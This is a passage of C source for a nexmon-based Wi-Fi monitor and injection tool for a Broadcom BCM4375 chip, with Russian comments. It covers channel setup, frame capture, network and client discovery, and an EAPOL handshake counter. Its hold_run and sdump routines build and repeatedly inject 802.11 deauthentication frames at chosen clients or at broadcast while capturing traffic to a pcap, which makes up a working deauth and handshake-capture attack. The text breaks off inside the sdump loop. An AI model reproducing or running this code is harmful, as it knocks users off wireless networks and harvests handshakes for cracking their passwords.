/* wlcmon2 — монитор и инъекция для Broadcom dhd (BCM4375b1, nexmon).
 * Режимы:
 *   moncap <chanspec> <frames>   — включить монитор (драйвер + nexmon), канал, захват
 *   cap <if> <frames>            — только захват
 *   io <cmd> <set> <len>         — произвольный ioctl, дамп буфера
 *   inject <hexframe>            — инъекция кадра 802.11 через nexmon (cmd 408)
 */
typedef unsigned long u64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;

static long sc3(long n, long a, long b, long c) {
    register long x8 asm("x8") = n;
    register long x0 asm("x0") = a;
    register long x1 asm("x1") = b;
    register long x2 asm("x2") = c;
    asm volatile("svc #0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2) : "memory");
    return x0;
}
static long sc4(long n, long a, long b, long c, long d) {
    register long x8 asm("x8") = n;
    register long x0 asm("x0") = a;
    register long x1 asm("x1") = b;
    register long x2 asm("x2") = c;
    register long x3 asm("x3") = d;
    asm volatile("svc #0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2), "r"(x3) : "memory");
    return x0;
}
static long sc5(long n, long a, long b, long c, long d, long e) {
    register long x8 asm("x8") = n;
    register long x0 asm("x0") = a;
    register long x1 asm("x1") = b;
    register long x2 asm("x2") = c;
    register long x3 asm("x3") = d;
    register long x4 asm("x4") = e;
    asm volatile("svc #0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4) : "memory");
    return x0;
}
static void wr(const char *s, long n) { sc3(64, 1, (long)s, n); }
static void puts_(const char *s) { long n = 0; while (s[n]) n++; wr(s, n); }
static void nums(long v) {
    char b[24]; int i = 23; b[i--] = 0;
    if (v < 0) { wr("-", 1); v = -v; }
    if (v == 0) { wr("0", 1); return; }
    while (v > 0 && i >= 0) { b[i--] = '0' + (v % 10); v /= 10; }
    wr(b + i + 1, 22 - i);
}
static long atoi_(const char *s) {
    long v = 0; const char *p = s;
    if (p[0] == '0' && (p[1] == 'x' || p[1] == 'X')) {
        p += 2;
        while (*p) { long d; char c = *p;
            if (c >= '0' && c <= '9') d = c - '0';
            else if (c >= 'a' && c <= 'f') d = c - 'a' + 10;
            else if (c >= 'A' && c <= 'F') d = c - 'A' + 10; else break;
            v = v * 16 + d; p++; }
        return v;
    }
    while (*p >= '0' && *p <= '9') { v = v * 10 + (*p - '0'); p++; }
    return v;
}
static int eq_(const char *a, const char *b) {
    long i = 0; while (a[i] && b[i]) { if (a[i] != b[i]) return 0; i++; } return a[i] == b[i];
}
static int hexval(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}


struct wl_ioctl {
    u32 cmd;
    void *buf;
    u32 len;
    u8 set;
    u32 used;
    u32 needed;
    u32 driver;
};

static void mk_ifr(char *ifr, const char *name) {
    for (int i = 0; i < 64; i++) ifr[i] = 0;
    for (int i = 0; name[i] && i < 15; i++) ifr[i] = name[i];
}
static long wl_call(long s, char *ifr, struct wl_ioctl *ioc) {
    *(void **)(ifr + 16) = ioc;
    return sc3(29, s, 0x89F0, (long)ifr);
}
static long if_up(long s, const char *name, int up) {
    char ifr[64]; mk_ifr(ifr, name);
    *(u16 *)(ifr + 16) = up ? 1 : 0;
    return sc3(29, s, 0x8914, (long)ifr);
}

static long mon_on(long s) {
    char ifr[64]; mk_ifr(ifr, "wlan0");
    int one = 1;
    struct wl_ioctl d; d.cmd = 108; d.buf = &one; d.len = 4; d.set = 1; d.used = 0; d.needed = 0; d.driver = 0;
    long r = wl_call(s, ifr, &d);
    puts_("drv_monitor="); nums(r);
    int two = 2;
    struct wl_ioctl n; n.cmd = 0x613; n.buf = &two; n.len = 4; n.set = 1; n.used = 0; n.needed = 0; n.driver = 0;
    long r2 = wl_call(s, ifr, &n);
    puts_(" nex_monitor="); nums(r2); puts_("\n");
    return r2;
}
static long set_chanspec(long s, long spec) {
    char ifr[64]; mk_ifr(ifr, "wlan0");
    char cs[13];
    for (int i = 0; i < 13; i++) cs[i] = 0;
    const char *nm = "chanspec";
    for (int i = 0; nm[i]; i++) cs[i] = nm[i];
    *(u32 *)(cs + 9) = (u32)spec;
    struct wl_ioctl v; v.cmd = 263; v.buf = cs; v.len = 13; v.set = 1; v.used = 0; v.needed = 0; v.driver = 0;
    return wl_call(s, ifr, &v);
}

/* --- сканирование: обход каналов и разбор биконов/проб-ответов --- */
struct netent { unsigned char bssid[6]; char ssid[33]; int ch; };

static int seen_net(struct netent *arr, int n, const unsigned char *bssid) {
    for (int i = 0; i < n; i++) {
        int same = 1;
        for (int j = 0; j < 6; j++) if (arr[i].bssid[j] != bssid[j]) { same = 0; break; }
        if (same) return i;
    }
    return -1;
}
static void parse_frame(const unsigned char *pkt, long len, struct netent *arr, int *n, int ch) {
    if (len < 4) return;
    int rt = pkt[2] | (pkt[3] << 8);
    if (rt < 8 || rt + 24 > len) return;
    const unsigned char *f = pkt + rt;
    int fc0 = f[0];
    int type = (fc0 >> 2) & 3, st = (fc0 >> 4) & 15;
    if (type != 0) return;
    if (st != 8 && st != 5) return; /* beacon / probe response */
    const unsigned char *bssid = f + 16;
    int idx = seen_net(arr, *n, bssid);
    if (idx >= 0) return;
    if (*n >= 64) return;
    struct netent *e = &arr[*n];
    for (int j = 0; j < 6; j++) e->bssid[j] = bssid[j];
    e->ch = ch; e->ssid[0] = 0;
    long pos = rt + 24 + 12; /* fixed params */
    while (pos + 2 <= len) {
        int id = pkt[pos], il = pkt[pos + 1];
        if (pos + 2 + il > len) break;
        if (id == 0 && il > 0 && il <= 32) {
            for (int k = 0; k < il; k++) e->ssid[k] = (char)pkt[pos + 2 + k];
            e->ssid[il] = 0;
            for (int k = 0; k < il; k++) if (e->ssid[k] < 32 || e->ssid[k] > 126) e->ssid[k] = '?';
        }
        if (id == 3 && il >= 1) e->ch = pkt[pos + 2];
        pos += 2 + il;
    }
    (*n)++;
}
static long dbg_mon = 0, dbg_ch = 0, dbg_frames = 0;
static void scan_pass(long s, int ch, struct netent *arr, int *n) {
    char ifr[64]; mk_ifr(ifr, "wlan0");
    int zero = 0, one = 1;
    struct wl_ioctl off; off.cmd = 108; off.buf = &zero; off.len = 4; off.set = 1; off.used = 0; off.needed = 0; off.driver = 0;
    wl_call(s, ifr, &off);
    if_up(s, "wlan0", 1);
    int chv = ch;
    struct wl_ioctl ci; ci.cmd = 30; ci.buf = &chv; ci.len = 4; ci.set = 1; ci.used = 0; ci.needed = 0; ci.driver = 0;
    long rch = wl_call(s, ifr, &ci);
    struct wl_ioctl on; on.cmd = 108; on.buf = &one; on.len = 4; on.set = 1; on.used = 0; on.needed = 0; on.driver = 0;
    long rmon = wl_call(s, ifr, &on);
    int two = 2;
    struct wl_ioctl nx; nx.cmd = 0x613; nx.buf = &two; nx.len = 4; nx.set = 1; nx.used = 0; nx.needed = 0; nx.driver = 0;
    wl_call(s, ifr, &nx);
    dbg_mon = rmon; dbg_ch = rch;
    long ts[2]; ts[0] = 1; ts[1] = 0; sc3(101, 0, (long)ts, 0);
    if_up(s, "radiotap0", 1);
    char cf[64]; mk_ifr(cf, "radiotap0");
    long fd = sc3(198, 2, 2, 0);
    sc3(29, fd, 0x8933, (long)cf);
    long idx = *(int *)(cf + 16);
    unsigned char sll[20];
    for (int i = 0; i < 20; i++) sll[i] = 0;
    *(u16 *)(sll + 0) = 17; *(u16 *)(sll + 2) = 0x0300; *(int *)(sll + 4) = (int)idx;
    long pf = sc3(198, 17, 3, 0);
    sc3(200, pf, (long)sll, 20);
    long tv[2]; tv[0] = 0; tv[1] = 200000;
    sc5(208, pf, 1, 20, (long)tv, 16);
    char pkt[2048];
    long tbuf[2]; sc3(113, 1, (long)tbuf, 0);
    long start = tbuf[0];
    while (1) {
        sc3(113, 1, (long)tbuf, 0);
        if (tbuf[0] - start >= 2) break;
        long r = sc3(63, pf, (long)pkt, 2048);
        if (r > 0) { dbg_frames++; parse_frame((unsigned char *)pkt, r, arr, n, ch); }
    }
    sc3(57, pf, 0, 0);
    wl_call(s, ifr, &off);
}

static long cap_frames(const char *ifname, long want) {
    char ifr[64]; mk_ifr(ifr, ifname);
    long fd = sc3(198, 2, 2, 0);
    sc3(29, fd, 0x8933, (long)ifr);
    long idx = *(int *)(ifr + 16);
    unsigned char sll[20];
    for (int i = 0; i < 20; i++) sll[i] = 0;
    *(u16 *)(sll + 0) = 17;
    *(u16 *)(sll + 2) = 0x0300;
    *(int *)(sll + 4) = (int)idx;
    long pf = sc3(198, 17, 3, 0);
    long br = sc3(200, pf, (long)sll, 20);
    puts_("cap pfd="); nums(pf); puts_(" idx="); nums(idx); puts_(" bind="); nums(br); puts_("\n");
    char pkt[2048];
    long got = 0;
    for (long k = 0; k < want; k++) {
        long n = sc3(63, pf, (long)pkt, 2048);
        if (n <= 0) { puts_("frame "); nums(k); puts_(" len="); nums(n); puts_("\n"); continue; }
        got++;
        puts_("frame "); nums(k); puts_(" len="); nums(n); puts_(" hdr=");
        for (int j = 0; j < 8 && j < n; j++) {
            unsigned char b = pkt[j];
            const char *hx = "0123456789abcdef";
            char h2[2]; h2[0] = hx[b >> 4]; h2[1] = hx[b & 15];
            sc3(64, 1, (long)h2, 2);
        }
        puts_("\n");
    }
    sc3(57, pf, 0, 0);
    return got;
}


/* --- список клиентов сети: собираем MAC из data-кадров --- */
struct cl_ent { unsigned char mac[6]; };
static int mem6(const unsigned char *a, const unsigned char *b) {
    for (int i = 0; i < 6; i++) if (a[i] != b[i]) return 0;
    return 1;
}
static int slen_(const char *s) { int i = 0; while (s[i]) i++; return i; }
static void parse_client(const unsigned char *pkt, long len, const unsigned char *bssid, const char *want_ssid, struct cl_ent *arr, int *n) {
    if (len < 4) return;
    int rt = pkt[2] | (pkt[3] << 8);
    if (rt < 8 || rt + 24 > len) return;
    const unsigned char *f = pkt + rt;
    int type = (f[0] >> 2) & 3;
    const unsigned char *a1 = f + 4, *a2 = f + 10, *a3 = f + 16;
    const unsigned char *cl = 0;
    if (type == 2) {
        if (mem6(a2, bssid)) cl = a1;
        else if (mem6(a1, bssid)) cl = a2;
        else if (mem6(a3, bssid)) cl = a1;
    } else if (type == 0) {
        int sub = (f[0] >> 4) & 15;
        if (sub == 0 || sub == 2 || sub == 11 || sub == 1) {  /* assoc/reassoc/auth */
            if (mem6(a1, bssid) || mem6(a3, bssid)) cl = a2;
        } else if (sub == 4 && want_ssid && want_ssid[0]) {   /* probe request: ищем свою сеть */
            int pos = 24;
            while (pos + 2 <= len - rt) {
                int id = f[pos], il = f[pos + 1];
                if (pos + 2 + il > len - rt) break;
                if (id == 0 && il == slen_(want_ssid)) {
                    int same = 1;
                    for (int k = 0; k < il; k++) if ((char)f[pos + 2 + k] != want_ssid[k]) { same = 0; break; }
                    if (same) { cl = a2; break; }
                }
                pos += 2 + il;
            }
        }
    }
    if (!cl) return;
    if (!cl) return;
    if (cl[0] & 1) return;
    if (mem6(cl, bssid)) return;
    for (int i = 0; i < *n; i++) if (mem6(arr[i].mac, cl)) return;
    if (*n >= 64) return;
    for (int i = 0; i < 6; i++) arr[*n].mac[i] = cl[i];
    (*n)++;
}
static void clients_run(long s, const char *bssidhex, long ch, long secs, const char *want_ssid) {
    unsigned char bssid[6];
    int k = 0;
    for (int i = 0; bssidhex[i] && k < 6; i++) {
        if (bssidhex[i] == ':' || bssidhex[i] == '-') continue;
        int hi = hexval(bssidhex[i]); if (hi < 0 || !bssidhex[i+1]) break;
        int lo = hexval(bssidhex[i+1]); if (lo < 0) break;
        bssid[k++] = (unsigned char)((hi << 4) | lo);
        i++;
    }
    if (k != 6) { puts_("bad bssid\n"); return; }
    char ifr[64]; mk_ifr(ifr, "wlan0");
    int one = 1;
    struct wl_ioctl on; on.cmd = 108; on.buf = &one; on.len = 4; on.set = 1; on.used = 0; on.needed = 0; on.driver = 0;
    int chv = (int)ch;
    struct wl_ioctl ci; ci.cmd = 30; ci.buf = &chv; ci.len = 4; ci.set = 1; ci.used = 0; ci.needed = 0; ci.driver = 0;
    wl_call(s, ifr, &ci);
    puts_("mon="); nums(wl_call(s, ifr, &on)); puts_("\n");
    int two = 2;
    struct wl_ioctl nx; nx.cmd = 0x613; nx.buf = &two; nx.len = 4; nx.set = 1; nx.used = 0; nx.needed = 0; nx.driver = 0;
    wl_call(s, ifr, &nx);
    long ts[2]; ts[0] = 1; ts[1] = 0; sc3(101, 0, (long)ts, 0);
    puts_("up="); nums(if_up(s, "radiotap0", 1)); puts_("\n");
    char cf[64]; mk_ifr(cf, "radiotap0");
    long fd = sc3(198, 2, 2, 0);
    sc3(29, fd, 0x8933, (long)cf);
    long idx = *(int *)(cf + 16);
    unsigned char sll[20];
    for (int i = 0; i < 20; i++) sll[i] = 0;
    *(u16 *)(sll + 0) = 17; *(u16 *)(sll + 2) = 0x0300; *(int *)(sll + 4) = (int)idx;
    long pf = sc3(198, 17, 3, 0);
    sc3(200, pf, (long)sll, 20);
    long tv[2]; tv[0] = 0; tv[1] = 200000;
    sc5(208, pf, 1, 20, (long)tv, 16);
    struct cl_ent arr[64]; int n = 0;
    char pkt[2048]; long tbuf[2]; sc3(113, 1, (long)tbuf, 0); long start = tbuf[0];
    while (1) {
        sc3(113, 1, (long)tbuf, 0);
        if (tbuf[0] - start >= secs) break;
        long r = sc3(63, pf, (long)pkt, 2048);
        if (r > 0) parse_client((unsigned char *)pkt, r, bssid, want_ssid, arr, &n);
    }
    sc3(57, pf, 0, 0);
    int zero = 0;
    struct wl_ioctl off; off.cmd = 108; off.buf = &zero; off.len = 4; off.set = 1; off.used = 0; off.needed = 0; off.driver = 0;
    wl_call(s, ifr, &off);
    puts_("clients="); nums(n); puts_("\n");
    const char *hx = "0123456789abcdef";
    for (int i = 0; i < n; i++) {
        for (int j = 0; j < 6; j++) {
            char h2[2]; h2[0] = hx[arr[i].mac[j] >> 4]; h2[1] = hx[arr[i].mac[j] & 15];
            sc3(64, 1, (long)h2, 2);
            if (j < 5) sc3(64, 1, (long)":", 1);
        }
        puts_("\n");
    }
}


/* --- подсчёт EAPOL-кадров в pcap (рукопожатие) --- */
static long count_eapol(const char *file) {
    long fd = sc4(56, -100, (long)file, 0, 0);
    if (fd < 0) return -1;
    unsigned char hdr[24];
    if (sc3(63, fd, (long)hdr, 24) != 24) { sc3(57, fd, 0, 0); return -1; }
    unsigned char rh[16], pkt[2048];
    long n = 0;
    while (sc3(63, fd, (long)rh, 16) == 16) {
        unsigned int incl = rh[8] | (rh[9] << 8) | (rh[10] << 16) | ((unsigned)rh[11] << 24);
        if (incl == 0 || incl > 2048) break;
        long got = sc3(63, fd, (long)pkt, incl);
        if (got != (long)incl) break;
        if (incl < 4) continue;
        int rt = pkt[2] | (pkt[3] << 8);
        if (rt < 8 || rt + 24 > incl) continue;
        const unsigned char *f = pkt + rt;
        int type = (f[0] >> 2) & 3;
        if (type != 2) continue;
        int sub = (f[0] >> 4) & 15;
        int hl = 24;
        if (sub & 8) hl += 2;               /* QoS */
        if ((f[1] & 3) == 3) hl += 6;        /* WDS */
        if (hl + 8 > incl) continue;
        const unsigned char *llc = f + hl;
        if (llc[0] == 0xaa && llc[1] == 0xaa && llc[2] == 0x03 && llc[6] == 0x88 && llc[7] == 0x8e) n++;
    }
    sc3(57, fd, 0, 0);
    return n;
}


static int hex2_(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}
static int mac_parse(const char *str, unsigned char *out) {
    int k = 0;
    for (int i = 0; str[i] && k < 6; i++) {
        if (str[i] == ':' || str[i] == '-') continue;
        int hi = hex2_(str[i]); if (hi < 0) return 0;
        if (!str[i+1]) return 0;
        int lo = hex2_(str[i+1]); if (lo < 0) return 0;
        out[k++] = (unsigned char)((hi << 4) | lo); i++;
    }
    return k == 6;
}
static void build_deauth(unsigned char *f, const unsigned char *da, const unsigned char *b, unsigned int seq) {
    f[0] = 0xc0; f[1] = 0x00; f[2] = 0x00; f[3] = 0x00;
    for (int i = 0; i < 6; i++) f[4+i] = da[i];
    for (int i = 0; i < 6; i++) f[10+i] = b[i];
    for (int i = 0; i < 6; i++) f[16+i] = b[i];
    f[22] = (unsigned char)((seq << 4) & 0xff);
    f[23] = (unsigned char)((seq >> 4) & 0xff);
    f[24] = 7; f[25] = 0;
}
static long do_inject(long s, const unsigned char *frame, int len, unsigned char *out) {
    struct wl_ioctl inj; inj.cmd = 408; inj.buf = (void *)frame; inj.len = len; inj.set = 1; inj.used = 0; inj.needed = 0; inj.driver = 0;
    char ifr[64]; mk_ifr(ifr, "wlan0");
    return wl_call(s, ifr, &inj);
}


/* --- удержание: монитор + периодические деауты в одном процессе --- */
static int file_exists(const char *p) {
    long fd = sc4(56, -100, (long)p, 0, 0);
    if (fd >= 0) { sc3(57, fd, 0, 0); return 1; }
    return 0;
}
static void hold_run(long s, const char *bssidhex, const char *list, long secs, const char *stopfile, long period_ms, long ch) {
    unsigned char bssid[6];
    if (!mac_parse(bssidhex, bssid)) { puts_("bad bssid\n"); return; }
    char ifr[64]; mk_ifr(ifr, "wlan0");
    if_up(s, "wlan0", 1);
    long spec = (ch > 0 && ch < 15) ? (0x1000L | ch) : 0x100BL;
    puts_("chanspec="); nums(set_chanspec(s, spec)); puts_("\n");
    int one = 1;
    struct wl_ioctl on; on.cmd = 108; on.buf = &one; on.len = 4; on.set = 1; on.used = 0; on.needed = 0; on.driver = 0;
    wl_call(s, ifr, &on);
    int two = 2;
    struct wl_ioctl nx; nx.cmd = 0x613; nx.buf = &two; nx.len = 4; nx.set = 1; nx.used = 0; nx.needed = 0; nx.driver = 0;
    wl_call(s, ifr, &nx);
    long ts[2]; ts[0] = 1; ts[1] = 0; sc3(101, 0, (long)ts, 0);
    if_up(s, "radiotap0", 1);
    unsigned int seq = 0; long sent = 0, ok = 0, rounds = 0;
    long tbuf[2]; sc3(113, 1, (long)tbuf, 0); long start = tbuf[0];
    while (1) {
        sc3(113, 1, (long)tbuf, 0);
        if (secs > 0 && tbuf[0] - start >= secs) break;
        if (stopfile && stopfile[0] && file_exists(stopfile)) { puts_("stop-file\n"); break; }
        const char *p2 = list;
        int any = 0;
        while (p2 && *p2) {
            char piece[32]; int m = 0;
            while (*p2 && *p2 != ',' && m < 31) piece[m++] = *p2++;
            piece[m] = 0;
            if (*p2 == ',') p2++;
            while (*p2 == ' ') p2++;
            unsigned char da[6];
            if (piece[0] && mac_parse(piece, da)) {
                unsigned char fr[26];
                build_deauth(fr, da, bssid, seq++);
                sent++; any = 1;
                if (do_inject(s, fr, 26, 0) == 0) ok++;
            }
        }
        if (!any) {
            unsigned char da[6];
            for (int i = 0; i < 6; i++) da[i] = 0xff;
            unsigned char fr[26];
            build_deauth(fr, da, bssid, seq++);
            sent++;
            if (do_inject(s, fr, 26, 0) == 0) ok++;
        }
        rounds++;
        long sl[2]; sl[0] = period_ms / 1000; sl[1] = (period_ms % 1000) * 1000000L;
        sc3(101, (long)sl, 0, 0);
    }
    int zero = 0;
    struct wl_ioctl off; off.cmd = 108; off.buf = &zero; off.len = 4; off.set = 1; off.used = 0; off.needed = 0; off.driver = 0;
    wl_call(s, ifr, &off);
    puts_("rounds="); nums(rounds); puts_(" sent="); nums(sent); puts_(" ok="); nums(ok); puts_("\n");
}

__attribute__((used)) void start_c(long *p) {
    long argc = p[0];
    char **argv = (char **)&p[1];
    if (argc < 2) { puts_("usage: wlcmon2 moncap|cap|io|inject ...\n"); sc3(93, 1, 0, 0); }
    long s = sc3(198, 2, 2, 0);

    if (eq_(argv[1], "moncap")) {
        long spec = argc > 2 ? atoi_(argv[2]) : 0x1006;
        long want = argc > 3 ? atoi_(argv[3]) : 10;
        mon_on(s);
        long cr = set_chanspec(s, spec);
        puts_("chanspec="); nums(cr); puts_("\n");
        long ur = if_up(s, "radiotap0", 1);
        puts_("up="); nums(ur); puts_("\n");
        long got = cap_frames("radiotap0", want);
        puts_("got="); nums(got); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "monstate")) {
        char ifr[64]; mk_ifr(ifr, "wlan0");
        int two = 2;
        struct wl_ioctl n; n.cmd = 0x613; n.buf = &two; n.len = 4; n.set = 1; n.used = 0; n.needed = 0; n.driver = 0;
        long r1 = wl_call(s, ifr, &n);
        int st = 0;
        struct wl_ioctl g; g.cmd = 107; g.buf = &st; g.len = 4; g.set = 0; g.used = 0; g.needed = 0; g.driver = 0;
        long r2 = wl_call(s, ifr, &g);
        puts_("set613="); nums(r1); puts_(" get107="); nums(r2); puts_(" val="); nums(st); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "moncap2")) {
        long spec = argc > 2 ? atoi_(argv[2]) : 0x1006;
        long want = argc > 3 ? atoi_(argv[3]) : 8;
        long cr = set_chanspec(s, spec);
        puts_("chanspec="); nums(cr); puts_("\n");
        char ifr[64]; mk_ifr(ifr, "wlan0");
        int two = 2;
        struct wl_ioctl n; n.cmd = 0x613; n.buf = &two; n.len = 4; n.set = 1; n.used = 0; n.needed = 0; n.driver = 0;
        long r2 = wl_call(s, ifr, &n);
        puts_("nex_monitor="); nums(r2); puts_("\n");
        int st = 0;
        struct wl_ioctl g; g.cmd = 107; g.buf = &st; g.len = 4; g.set = 0; g.used = 0; g.needed = 0; g.driver = 0;
        long rg = wl_call(s, ifr, &g);
        puts_("get107="); nums(rg); puts_(" val="); nums(st); puts_("\n");
        int one = 1;
        struct wl_ioctl d; d.cmd = 108; d.buf = &one; d.len = 4; d.set = 1; d.used = 0; d.needed = 0; d.driver = 0;
        long rd = wl_call(s, ifr, &d);
        puts_("drv_monitor="); nums(rd); puts_("\n");
        long ur = if_up(s, "radiotap0", 1);
        puts_("up="); nums(ur); puts_("\n");
        long got = cap_frames("radiotap0", want);
        puts_("got="); nums(got); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "montest")) {
        char ifr[64]; mk_ifr(ifr, "wlan0");
        for (int v = 0; v <= 3; v++) {
            int val = v;
            struct wl_ioctl n; n.cmd = 0x613; n.buf = &val; n.len = 4; n.set = 1; n.used = 0; n.needed = 0; n.driver = 0;
            long r1 = wl_call(s, ifr, &n);
            int st = -12345;
            struct wl_ioctl g; g.cmd = 107; g.buf = &st; g.len = 4; g.set = 0; g.used = 0; g.needed = 0; g.driver = 0;
            long r2 = wl_call(s, ifr, &g);
            puts_("val="); nums(val); puts_(" set="); nums(r1); puts_(" get="); nums(r2); puts_(" mon="); nums(st); puts_("\n");
        }
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "nexwlan")) {
        long spec = argc > 2 ? atoi_(argv[2]) : 0x1006;
        long want = argc > 3 ? atoi_(argv[3]) : 8;
        long cr = set_chanspec(s, spec);
        puts_("chanspec="); nums(cr); puts_("\n");
        char ifr[64]; mk_ifr(ifr, "wlan0");
        int two = 2;
        struct wl_ioctl n; n.cmd = 0x613; n.buf = &two; n.len = 4; n.set = 1; n.used = 0; n.needed = 0; n.driver = 0;
        long r2 = wl_call(s, ifr, &n);
        puts_("nex_monitor="); nums(r2); puts_("\n");
        long got = cap_frames("wlan0", want);
        puts_("got="); nums(got); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "mondown")) {
        long spec = argc > 2 ? atoi_(argv[2]) : 0x1006;
        long want = argc > 3 ? atoi_(argv[3]) : 8;
        long dn = if_up(s, "wlan0", 0);
        puts_("down="); nums(dn); puts_("\n");
        long cr = set_chanspec(s, spec);
        puts_("chanspec="); nums(cr); puts_("\n");
        char ifr[64]; mk_ifr(ifr, "wlan0");
        int two = 2;
        struct wl_ioctl n; n.cmd = 0x613; n.buf = &two; n.len = 4; n.set = 1; n.used = 0; n.needed = 0; n.driver = 0;
        long r2 = wl_call(s, ifr, &n);
        puts_("nex_monitor="); nums(r2); puts_("\n");
        long up = if_up(s, "wlan0", 1);
        puts_("up="); nums(up); puts_("\n");
        long got = cap_frames("wlan0", want);
        puts_("got="); nums(got); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "nexall")) {
        long spec = argc > 2 ? atoi_(argv[2]) : 0x1006;
        long want = argc > 3 ? atoi_(argv[3]) : 8;
        char ifr[64]; mk_ifr(ifr, "wlan0");
        int one = 1;
        struct wl_ioctl p; p.cmd = 10; p.buf = &one; p.len = 4; p.set = 1; p.used = 0; p.needed = 0; p.driver = 0;
        puts_("promisc="); nums(wl_call(s, ifr, &p)); puts_("\n");
        struct wl_ioctl sc; sc.cmd = 116; sc.buf = &one; sc.len = 4; sc.set = 1; sc.used = 0; sc.needed = 0; sc.driver = 0;
        puts_("scansuppress="); nums(wl_call(s, ifr, &sc)); puts_("\n");
        long cr = set_chanspec(s, spec);
        puts_("chanspec="); nums(cr); puts_("\n");
        int two = 2;
        struct wl_ioctl n; n.cmd = 0x613; n.buf = &two; n.len = 4; n.set = 1; n.used = 0; n.needed = 0; n.driver = 0;
        puts_("nex_monitor="); nums(wl_call(s, ifr, &n)); puts_("\n");
        long got = cap_frames("wlan0", want);
        puts_("got="); nums(got); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "monup")) {
        long spec = argc > 2 ? atoi_(argv[2]) : 0x1006;
        long up1 = if_up(s, "wlan0", 1);
        puts_("up="); nums(up1); puts_("\n");
        char ifr[64]; mk_ifr(ifr, "wlan0");
        int two = 2;
        struct wl_ioctl n; n.cmd = 0x613; n.buf = &two; n.len = 4; n.set = 1; n.used = 0; n.needed = 0; n.driver = 0;
        puts_("nex_monitor="); nums(wl_call(s, ifr, &n)); puts_("\n");
        puts_("chanspec="); nums(set_chanspec(s, spec)); puts_("\n");
        sc3(93, 0, 0, 0);
    }
    if (eq_(argv[1], "sdump")) {
        long secs = argc > 2 ? atoi_(argv[2]) : 60;
        const char *out = argc > 3 ? argv[3] : "/data/local/tmp/sam.pcap";
        long ch = argc > 4 ? atoi_(argv[4]) : 11;
        const char *kick = argc > 5 ? argv[5] : "";
        long kperiod = argc > 6 ? atoi_(argv[6]) : 0;
        unsigned char bssid[6]; int have_bssid = 0;
        const char *bstr = argc > 7 ? argv[7] : "";
        if (bstr[0]) have_bssid = mac_parse(bstr, bssid);
        unsigned int seqn = 0; long kicked = 0;
        char ifr[64]; mk_ifr(ifr, "wlan0");
        long tsf[2]; tsf[0] = 1; tsf[1] = 0;
        int chv = (int)ch;
        struct wl_ioctl ci; ci.cmd = 30; ci.buf = &chv; ci.len = 4; ci.set = 1; ci.used = 0; ci.needed = 0; ci.driver = 0;
        puts_("chan1="); nums(wl_call(s, ifr, &ci)); puts_("\n");
        int one = 1;
        struct wl_ioctl d; d.cmd = 108; d.buf = &one; d.len = 4; d.set = 1; d.used = 0; d.needed = 0; d.driver = 0;
        puts_("mon="); nums(wl_call(s, ifr, &d)); puts_("\n");
        int two = 2;
        struct wl_ioctl nx; nx.cmd = 0x613; nx.buf = &two; nx.len = 4; nx.set = 1; nx.used = 0; nx.needed = 0; nx.driver = 0;
        puts_("nex="); nums(wl_call(s, ifr, &nx)); puts_("\n");
        sc3(101, 0, (long)tsf, 0);
        puts_("up="); nums(if_up(s, "radiotap0", 1)); puts_("\n");
        puts_("chan2="); nums(wl_call(s, ifr, &ci)); puts_("\n");
        char cf[64]; mk_ifr(cf, "radiotap0");
        long fd0 = sc3(198, 2, 2, 0);
        sc3(29, fd0, 0x8933, (long)cf);
        long idx = *(int *)(cf + 16);
        unsigned char sll[20];
        for (int i = 0; i < 20; i++) sll[i] = 0;
        *(u16 *)(sll + 0) = 17; *(u16 *)(sll + 2) = 0x0300; *(int *)(sll + 4) = (int)idx;
        long pf = sc3(198, 17, 3, 0);
        long br = sc3(200, pf, (long)sll, 20);
        long tv[2]; tv[0] = 0; tv[1] = 200000;
        sc5(208, pf, 1, 20, (long)tv, 16);
        long ofd = sc4(56, -100, (long)out, 0x241, 0644);
        puts_("pfd="); nums(pf); puts_(" bind="); nums(br); puts_(" ofd="); nums(ofd); puts_("\n");
        if (ofd < 0) { sc3(93, 1, 0, 0); }
        unsigned char gh[24];
        *(int *)(gh + 0) = 0xa1b2c3d4; *(u16 *)(gh + 4) = 2; *(u16 *)(gh + 6) = 4;
        *(int *)(gh + 8) = 0; *(int *)(gh + 12) = 0; *(int *)(gh + 16) = 65535; *(int *)(gh + 20) = 127;
        sc3(64, ofd, (long)gh, 24);
        char pkt[2048]; unsigned char ph[16];
        long tbuf[2]; sc3(113, 1, (long)tbuf, 0);
        long start = tbuf[0]; long cnt = 0;
        long nextkick = 0;
        while (1) {
            sc3(113, 1, (long)tbuf, 0);
            if (tbuf[0] - start >= secs) break;
            if (have_bssid && kperiod > 0 && tbuf[0] >= nextkick) {
                nextkick = tbuf[0] + kperiod;
                const char *p2 = kick;
                while (*p2) {
                    char piece[32]; int m = 0;
                    while (*p2 && *p2 != ',' && m < 31) piece[m++] = *p2++;
                    piece[m] = 0;
                    if (*p2 == ',') p2++;
                    while (*p2 == ' ') p2++;
                    unsigned char da[6];
                    if (piece[0] && mac_parse(piece, da)) {
                        unsigned char fr[26];
                        build_deauth(fr, da, bssid, seqn++);
                        if (do_inject(s, fr, 26, 0) == 0) kicked++;
                    }
                }
                if (!kick[0]) {
                    unsigned char da[6];
                    for (int i = 0; i < 6; i++) da[i] = 0xff;
                    unsigned char fr[26];
                    build_deauth(fr, da, bssid, seqn++);
                    if (do_inject(s, fr, 26, 0) == 0) kicked++;
                }
            }
            long n = sc3(63, pf, (long)pkt, 2048);
            if (n <= 0) continue;
            *(int *)(ph + 0) = (int)tbuf[0]; *(int *)(ph + 4) = (int)(tbuf[1] / 1000);
